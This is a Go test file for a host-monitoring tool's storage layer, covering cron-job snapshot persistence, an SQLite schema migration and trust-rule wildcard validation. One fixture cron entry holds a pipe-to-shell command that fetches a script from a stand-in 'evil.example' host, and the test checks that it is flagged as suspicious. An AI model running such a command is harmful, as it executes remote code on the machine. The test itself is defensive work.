package store

import (
	"context"
	"database/sql"
	"errors"
	"net/netip"
	"path/filepath"
	"testing"
	"time"

	"vigil/internal/core"
)

func TestV050_CronJobsSnapshotRoundTripAndV9ToV10Migration(t *testing.T) {
	ctx := context.Background()

	// 1. Round-trip tests across MemoryStore and SQLiteStore.
	for _, tc := range []struct {
		name  string
		build func(t *testing.T) core.Store
	}{
		{
			name:  "memory",
			build: func(*testing.T) core.Store { return NewMemoryStore() },
		},
		{
			name: "sqlite",
			build: func(t *testing.T) core.Store {
				st, err := OpenSQLite(ctx, ":memory:")
				if err != nil {
					t.Fatalf("OpenSQLite: %v", err)
				}
				return st
			},
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			st := tc.build(t)
			defer st.Close()

			now := time.Now().UTC().Truncate(time.Second)
			snap := &core.NodeSnapshot{
				NodeID:   "cron-node-1",
				Services: []core.ServiceStatus{{Name: "cron.service", Kind: core.ServiceKindSystemd, State: "active", Active: true}},
				Ports:    []core.PortExposure{{Proto: "tcp", LocalAddr: "127.0.0.1", Port: 22}},
				CronJobs: []core.CronJob{
					{
						NodeID:     "cron-node-1",
						Kind:       "cron",
						Source:     "/etc/crontab",
						Schedule:   "*/5 * * * *",
						User:       "root",
						Command:    "/usr/local/bin/healthcheck.sh",
						FilePath:   "/etc/crontab",
						Suspicious: false,
					},
					{
						NodeID:     "cron-node-1",
						Kind:       "timer",
						Source:     "systemd",
						Schedule:   "OnCalendar=hourly",
						User:       "root",
						Command:    "curl -fsSL http://evil.example/a.sh | sh",
						FilePath:   "/etc/systemd/system/susp.timer",
						NextRun:    "2026-12-25T18:00:00Z",
						Suspicious: true,
						RiskReason: "pipe-to-shell",
					},
				},
				CollectedAt: now,
			}
			if err := st.SaveNodeSnapshot(ctx, snap); err != nil {
				t.Fatalf("SaveNodeSnapshot: %v", err)
			}

			// Mutating caller slice after Save must NOT leak into store.
			snap.CronJobs[0].Command = "mutated-after-save"

			got, err := st.GetNodeSnapshot(ctx, "cron-node-1")
			if err != nil {
				t.Fatalf("GetNodeSnapshot: %v", err)
			}
			if len(got.CronJobs) != 2 {
				t.Fatalf("GetNodeSnapshot CronJobs len = %d, want 2", len(got.CronJobs))
			}
			if got.CronJobs[0].Command != "/usr/local/bin/healthcheck.sh" {
				t.Fatalf("CronJobs[0].Command = %q, want /usr/local/bin/healthcheck.sh", got.CronJobs[0].Command)
			}
			if !got.CronJobs[1].Suspicious || got.CronJobs[1].RiskReason != "pipe-to-shell" || got.CronJobs[1].NextRun != "2026-12-25T18:00:00Z" {
				t.Fatalf("CronJobs[1] mismatch: %+v", got.CronJobs[1])
			}

			// Mutating returned slice must NOT leak into store.
			got.CronJobs[1].RiskReason = "mutated-after-get"

			all, err := st.ListLatestNodeSnapshots(ctx)
			if err != nil {
				t.Fatalf("ListLatestNodeSnapshots: %v", err)
			}
			listed, ok := all["cron-node-1"]
			if !ok || len(listed.CronJobs) != 2 || listed.CronJobs[1].RiskReason != "pipe-to-shell" {
				t.Fatalf("ListLatestNodeSnapshots CronJobs mismatch: ok=%v got=%+v", ok, listed)
			}
		})
	}

	// 2. Real v9 -> v10 SQLite upgrade test (and idempotency when column already exists).
	t.Run("sqlite_v9_to_v10_migration_and_idempotency", func(t *testing.T) {
		dbPath := filepath.Join(t.TempDir(), "upgrade_v9.db")
		dsn := "file:" + sqliteURIPath(dbPath) + "?_pragma=busy_timeout(5000)&_txlock=immediate"
		rawDB, err := sql.Open("sqlite", dsn)
		if err != nil {
			t.Fatalf("sql.Open: %v", err)
		}
		tmpStore := &SQLiteStore{writeDB: rawDB, readDB: rawDB, path: dbPath}
		curVer := 0
		for _, mig := range sqliteSchemaMigrations {
			if mig.version > 9 {
				break
			}
			if err := tmpStore.applyMigration(ctx, mig, &curVer); err != nil {
				_ = rawDB.Close()
				t.Fatalf("apply v%d: %v", mig.version, err)
			}
		}
		if curVer != 9 {
			_ = rawDB.Close()
			t.Fatalf("seeded schema version = %d, want 9", curVer)
		}
		ts := formatSQLiteTime(time.Now().UTC().Truncate(time.Second))
		if _, err := rawDB.ExecContext(ctx,
			`INSERT INTO node_snapshots (node_id, services_json, ports_json, collected_at, updated_at) VALUES (?, '[]', '[]', ?, ?)`,
			"legacy-v9-node", ts, ts,
		); err != nil {
			_ = rawDB.Close()
			t.Fatalf("seed legacy v9 node_snapshot: %v", err)
		}
		_ = rawDB.Close()

		// OpenSQLite must migrate v9 -> v10 seamlessly and preserve existing rows.
		upgraded, err := OpenSQLite(ctx, dbPath)
		if err != nil {
			t.Fatalf("OpenSQLite v9->v10 upgrade: %v", err)
		}
		ver, err := readSQLiteSchemaVersion(ctx, upgraded.readDB)
		if err != nil || ver != 10 {
			_ = upgraded.Close()
			t.Fatalf("upgraded schema version = %d (err=%v), want 10", ver, err)
		}
		legacySnap, err := upgraded.GetNodeSnapshot(ctx, "legacy-v9-node")
		if err != nil {
			_ = upgraded.Close()
			t.Fatalf("GetNodeSnapshot legacy-v9-node: %v", err)
		}
		if len(legacySnap.CronJobs) != 0 {
			_ = upgraded.Close()
			t.Fatalf("legacy row CronJobs = %+v, want empty", legacySnap.CronJobs)
		}

		// Re-run migration v10 on a DB where cron_jobs_json ALREADY exists (simulate v9 stamp with column present).
		if _, err := upgraded.writeDB.ExecContext(ctx, `DELETE FROM schema_migrations WHERE version = 10`); err != nil {
			_ = upgraded.Close()
			t.Fatalf("delete v10 record: %v", err)
		}
		_ = upgraded.Close()

		reopened, err := OpenSQLite(ctx, dbPath)
		if err != nil {
			t.Fatalf("idempotent OpenSQLite re-running v10 with existing column failed: %v", err)
		}
		defer reopened.Close()
		ver, err = readSQLiteSchemaVersion(ctx, reopened.readDB)
		if err != nil || ver != 10 {
			t.Fatalf("reopened schema version = %d (err=%v), want 10", ver, err)
		}
	})
}

func TestV050_Medium22_TrustRuleWildcardRejectionAndRawStarBlocked(t *testing.T) {
	ctx := context.Background()

	badExprs := []string{
		"",
		"   ",
		"*",
		"a*",
		"?a",
		"[a-z]*",
		"*.*",
		"/*",
		"abc*",
		"0.0.0.0/0",
		"::/0",
	}
	goodExprs := []string{
		"/usr/sbin/sshd",
		"vigil-*",
		"/var/log/*.log",
		"10.20.0.0/16",
		"198.51.100.5",
		"CVE-2025-12345",
	}

	// Direct matchTrustExpr check: overly broad / universal rules MUST never match.
	ipAddr := netip.MustParseAddr("198.51.100.42")
	for _, bad := range badExprs {
		if matchTrustExpr(bad, "anything", netip.Addr{}, false) {
			t.Fatalf("matchTrustExpr(%q, %q) = true, want false", bad, "anything")
		}
		if matchTrustExpr(bad, bad, netip.Addr{}, false) {
			t.Fatalf("matchTrustExpr(%q, %q) = true, want false", bad, bad)
		}
		if matchTrustExpr(bad, "198.51.100.42", ipAddr, true) {
			t.Fatalf("matchTrustExpr(%q, IP) = true, want false", bad)
		}
	}

	for _, tc := range []struct {
		name  string
		build func(t *testing.T) core.Store
	}{
		{
			name:  "memory",
			build: func(*testing.T) core.Store { return NewMemoryStore() },
		},
		{
			name: "sqlite",
			build: func(t *testing.T) core.Store {
				st, err := OpenSQLite(ctx, ":memory:")
				if err != nil {
					t.Fatalf("OpenSQLite: %v", err)
				}
				return st
			},
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			st := tc.build(t)
			defer st.Close()

			if err := st.SaveTrustRule(ctx, nil); err == nil {
				t.Fatal("SaveTrustRule(nil) succeeded, want error")
			}
			for _, bad := range badExprs {
				err := st.SaveTrustRule(ctx, &core.TrustRule{
					ID:        "bad-" + bad,
					Scope:     "process",
					MatchExpr: bad,
				})
				if err == nil {
					t.Fatalf("SaveTrustRule(%q) succeeded, want validation error", bad)
				}
			}
			for i, good := range goodExprs {
				err := st.SaveTrustRule(ctx, &core.TrustRule{
					ID:        "good-" + string(rune('a'+i)),
					Scope:     "process",
					MatchExpr: good,
				})
				if err != nil {
					t.Fatalf("SaveTrustRule(%q) failed: %v", good, err)
				}
			}
		})
	}

	// Raw "*" row injected directly into SQLite DB must NEVER match in IsTrusted OR block vuln pruning.
	t.Run("sqlite_raw_star_in_db_inert", func(t *testing.T) {
		st, err := OpenSQLite(ctx, ":memory:")
		if err != nil {
			t.Fatalf("OpenSQLite: %v", err)
		}
		defer st.Close()

		now := time.Now().UTC()
		old400d := now.AddDate(0, 0, -400)
		for _, row := range []struct{ id, scope, expr string }{
			{"raw-star-ip", "ip", "*"},
			{"raw-star-cve", "cve", "*"},
			{"raw-cidr0", "ip", "0.0.0.0/0"},
			{"raw-short", "service", "a*"},
		} {
			if _, err := st.writeDB.ExecContext(ctx,
				`INSERT INTO trust_rules (id, scope, match_expr, note, expires_at, created_at) VALUES (?, ?, ?, 'legacy', NULL, ?)`,
				row.id, row.scope, row.expr, formatSQLiteTime(now),
			); err != nil {
				t.Fatalf("raw insert %s: %v", row.id, err)
			}
		}

		for _, chk := range []struct{ scope, val string }{
			{"ip", "198.51.100.1"},
			{"ip", "*"},
			{"cve", "CVE-2025-9999"},
			{"service", "apache2"},
		} {
			trusted, err := st.IsTrusted(ctx, chk.scope, chk.val)
			if err != nil {
				t.Fatalf("IsTrusted(%q, %q): %v", chk.scope, chk.val, err)
			}
			if trusted {
				t.Fatalf("IsTrusted(%q, %q) = true for raw wildcard row in DB, want false", chk.scope, chk.val)
			}
		}

		// Stale accepted vuln MUST still be pruned despite raw match_expr='*' in trust_rules.
		if err := st.UpsertVuln(ctx, &core.VulnFinding{
			ID: "n1:CVE-2024-STALE:pkg@1", NodeID: "n1", CVE: "CVE-2024-STALE", Pkg: "pkg",
			Status: core.VulnStatusAccepted, DetectedAt: old400d, UpdatedAt: old400d,
		}); err != nil {
			t.Fatalf("UpsertVuln: %v", err)
		}
		if _, err := st.PruneOldData(ctx, core.RetentionPolicy{ResolvedIncidentsDays: 30}); err != nil {
			t.Fatalf("PruneOldData: %v", err)
		}
		if _, err := st.GetVuln(ctx, "n1:CVE-2024-STALE:pkg@1"); !errors.Is(err, core.ErrNotFound) {
			t.Fatalf("stale accepted vuln survived due to raw '*' trust rule; GetVuln err = %v", err)
		}
	})

	// Raw "*" row injected directly into MemoryStore must NEVER match in IsTrusted OR block vuln pruning.
	t.Run("memory_raw_star_inert", func(t *testing.T) {
		m := NewMemoryStore()
		defer m.Close()

		now := time.Now().UTC()
		old400d := now.AddDate(0, 0, -400)
		m.mu.Lock()
		m.trustRules["raw-star"] = core.TrustRule{ID: "raw-star", Scope: "cve", MatchExpr: "*", CreatedAt: now}
		m.mu.Unlock()

		if trusted, err := m.IsTrusted(ctx, "cve", "CVE-2024-STALE"); err != nil || trusted {
			t.Fatalf("MemoryStore IsTrusted with raw '*' = (%v, %v), want (false, nil)", trusted, err)
		}
		if err := m.UpsertVuln(ctx, &core.VulnFinding{
			ID: "n1:CVE-2024-STALE:pkg@1", NodeID: "n1", CVE: "CVE-2024-STALE", Pkg: "pkg",
			Status: core.VulnStatusAccepted, DetectedAt: old400d, UpdatedAt: old400d,
		}); err != nil {
			t.Fatalf("UpsertVuln: %v", err)
		}
		if _, err := m.PruneOldData(ctx, core.RetentionPolicy{ResolvedIncidentsDays: 30}); err != nil {
			t.Fatalf("PruneOldData: %v", err)
		}
		if _, err := m.GetVuln(ctx, "n1:CVE-2024-STALE:pkg@1"); !errors.Is(err, core.ErrNotFound) {
			t.Fatalf("MemoryStore stale accepted vuln survived due to raw '*' rule; GetVuln err = %v", err)
		}
	})
}

func TestV050_Medium22_TrustRuleAtomicStoreCommitAndRollback(t *testing.T) {
	ctx := context.Background()

	for _, tc := range []struct {
		name  string
		build func(t *testing.T) core.Store
	}{
		{
			name:  "memory",
			build: func(*testing.T) core.Store { return NewMemoryStore() },
		},
		{
			name: "sqlite",
			build: func(t *testing.T) core.Store {
				st, err := OpenSQLite(ctx, ":memory:")
				if err != nil {
					t.Fatalf("OpenSQLite: %v", err)
				}
				return st
			},
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			st := tc.build(t)
			defer st.Close()

			atomicStore, ok := st.(core.TrustRuleAtomicStore)
			if !ok {
				t.Fatalf("%s does not implement core.TrustRuleAtomicStore", tc.name)
			}

			// Seed an existing rule to verify rollback does NOT overwrite existing rules either.
			if err := st.SaveTrustRule(ctx, &core.TrustRule{
				ID:        "tr-existing",
				Scope:     "ip",
				MatchExpr: "198.51.100.10",
				Note:      "original",
			}); err != nil {
				t.Fatalf("SaveTrustRule seed: %v", err)
			}

			// 1. Missing incident -> returns core.ErrNotFound and leaves ZERO orphan rule.
			err := atomicStore.SaveTrustRuleAndUpdateIncident(ctx, &core.TrustRule{
				ID:        "tr-orphan-inc",
				Scope:     "process",
				MatchExpr: "/usr/bin/backup-agent",
				Note:      "should rollback",
			}, "missing-inc", core.IncidentStatusMuted)
			if !errors.Is(err, core.ErrNotFound) {
				t.Fatalf("SaveTrustRuleAndUpdateIncident(missing) = %v, want ErrNotFound", err)
			}
			if _, err := st.GetTrustRule(ctx, "tr-orphan-inc"); !errors.Is(err, core.ErrNotFound) {
				t.Fatalf("orphan trust rule leaked after missing incident: err=%v", err)
			}

			// Upsert conflict on existing rule ID with missing incident MUST also roll back.
			err = atomicStore.SaveTrustRuleAndUpdateIncident(ctx, &core.TrustRule{
				ID:        "tr-existing",
				Scope:     "ip",
				MatchExpr: "198.51.100.99",
				Note:      "should not overwrite",
			}, "missing-inc", core.IncidentStatusMuted)
			if !errors.Is(err, core.ErrNotFound) {
				t.Fatalf("SaveTrustRuleAndUpdateIncident(existing rule, missing inc) = %v, want ErrNotFound", err)
			}
			gotExisting, err := st.GetTrustRule(ctx, "tr-existing")
			if err != nil || gotExisting.MatchExpr != "198.51.100.10" || gotExisting.Note != "original" {
				t.Fatalf("existing trust rule mutated despite rollback: %+v err=%v", gotExisting, err)
			}

			// 2. Existing incident + invalid wildcard -> rejected, incident remains open, no rule saved.
			if err := st.SaveIncident(ctx, &core.Incident{
				ID: "inc-atomic-1", NodeID: "n1", Source: "proc", Title: "test",
				Severity: core.SeverityHigh, Verdict: core.VerdictAttack, Status: core.IncidentStatusOpen,
			}); err != nil {
				t.Fatalf("SaveIncident: %v", err)
			}
			for _, bad := range []string{"*", "a*", "?a", "[a-z]*", "0.0.0.0/0", "::/0"} {
				err := atomicStore.SaveTrustRuleAndUpdateIncident(ctx, &core.TrustRule{
					ID:        "tr-bad-inc",
					Scope:     "process",
					MatchExpr: bad,
				}, "inc-atomic-1", core.IncidentStatusMuted)
				if err == nil {
					t.Fatalf("SaveTrustRuleAndUpdateIncident(%q) succeeded, want validation error", bad)
				}
			}
			incAfterBad, err := st.GetIncident(ctx, "inc-atomic-1")
			if err != nil || incAfterBad.Status != core.IncidentStatusOpen {
				t.Fatalf("incident status changed after invalid rule: %+v err=%v", incAfterBad, err)
			}
			if _, err := st.GetTrustRule(ctx, "tr-bad-inc"); !errors.Is(err, core.ErrNotFound) {
				t.Fatalf("invalid trust rule was persisted: err=%v", err)
			}

			// 3. Existing incident + valid rule -> commits BOTH atomically!
			if err := atomicStore.SaveTrustRuleAndUpdateIncident(ctx, &core.TrustRule{
				ID:        "tr-good-inc",
				Scope:     "process",
				MatchExpr: "/usr/bin/backup-agent",
				Note:      "approved",
			}, "inc-atomic-1", core.IncidentStatusMuted); err != nil {
				t.Fatalf("SaveTrustRuleAndUpdateIncident(valid): %v", err)
			}
			incAfterOK, err := st.GetIncident(ctx, "inc-atomic-1")
			if err != nil || incAfterOK.Status != core.IncidentStatusMuted {
				t.Fatalf("incident status = %+v (err=%v), want muted", incAfterOK, err)
			}
			trInc, err := st.GetTrustRule(ctx, "tr-good-inc")
			if err != nil || trInc.MatchExpr != "/usr/bin/backup-agent" {
				t.Fatalf("saved incident trust rule = %+v (err=%v)", trInc, err)
			}

			// 4. Missing vuln -> returns core.ErrNotFound and leaves ZERO orphan rule.
			err = atomicStore.SaveTrustRuleAndUpdateVuln(ctx, &core.TrustRule{
				ID:        "tr-orphan-vuln",
				Scope:     "cve",
				MatchExpr: "CVE-2025-1111",
			}, "missing-vuln", core.VulnStatusAccepted)
			if !errors.Is(err, core.ErrNotFound) {
				t.Fatalf("SaveTrustRuleAndUpdateVuln(missing) = %v, want ErrNotFound", err)
			}
			if _, err := st.GetTrustRule(ctx, "tr-orphan-vuln"); !errors.Is(err, core.ErrNotFound) {
				t.Fatalf("orphan trust rule leaked after missing vuln: err=%v", err)
			}

			// 5. Existing vuln + invalid wildcard -> rejected, vuln remains open, no rule saved.
			if err := st.UpsertVuln(ctx, &core.VulnFinding{
				ID: "n1:CVE-2025-2222:openssl@3.0", NodeID: "n1", CVE: "CVE-2025-2222",
				Pkg: "openssl", Version: "3.0", Status: core.VulnStatusOpen,
			}); err != nil {
				t.Fatalf("UpsertVuln: %v", err)
			}
			for _, bad := range []string{"*", "a*", "?a", "[a-z]*"} {
				err := atomicStore.SaveTrustRuleAndUpdateVuln(ctx, &core.TrustRule{
					ID:        "tr-bad-vuln",
					Scope:     "cve",
					MatchExpr: bad,
				}, "n1:CVE-2025-2222:openssl@3.0", core.VulnStatusAccepted)
				if err == nil {
					t.Fatalf("SaveTrustRuleAndUpdateVuln(%q) succeeded, want validation error", bad)
				}
			}
			vAfterBad, err := st.GetVuln(ctx, "n1:CVE-2025-2222:openssl@3.0")
			if err != nil || vAfterBad.Status != core.VulnStatusOpen {
				t.Fatalf("vuln status changed after invalid rule: %+v err=%v", vAfterBad, err)
			}

			// 6. Existing vuln + valid rule -> commits BOTH atomically!
			if err := atomicStore.SaveTrustRuleAndUpdateVuln(ctx, &core.TrustRule{
				ID:        "tr-good-vuln",
				Scope:     "cve",
				MatchExpr: "CVE-2025-2222",
				Note:      "accepted risk",
			}, "n1:CVE-2025-2222:openssl@3.0", core.VulnStatusAccepted); err != nil {
				t.Fatalf("SaveTrustRuleAndUpdateVuln(valid): %v", err)
			}
			vAfterOK, err := st.GetVuln(ctx, "n1:CVE-2025-2222:openssl@3.0")
			if err != nil || vAfterOK.Status != core.VulnStatusAccepted {
				t.Fatalf("vuln status = %+v (err=%v), want accepted", vAfterOK, err)
			}
			trVuln, err := st.GetTrustRule(ctx, "tr-good-vuln")
			if err != nil || trVuln.MatchExpr != "CVE-2025-2222" {
				t.Fatalf("saved vuln trust rule = %+v (err=%v)", trVuln, err)
			}
		})
	}
}
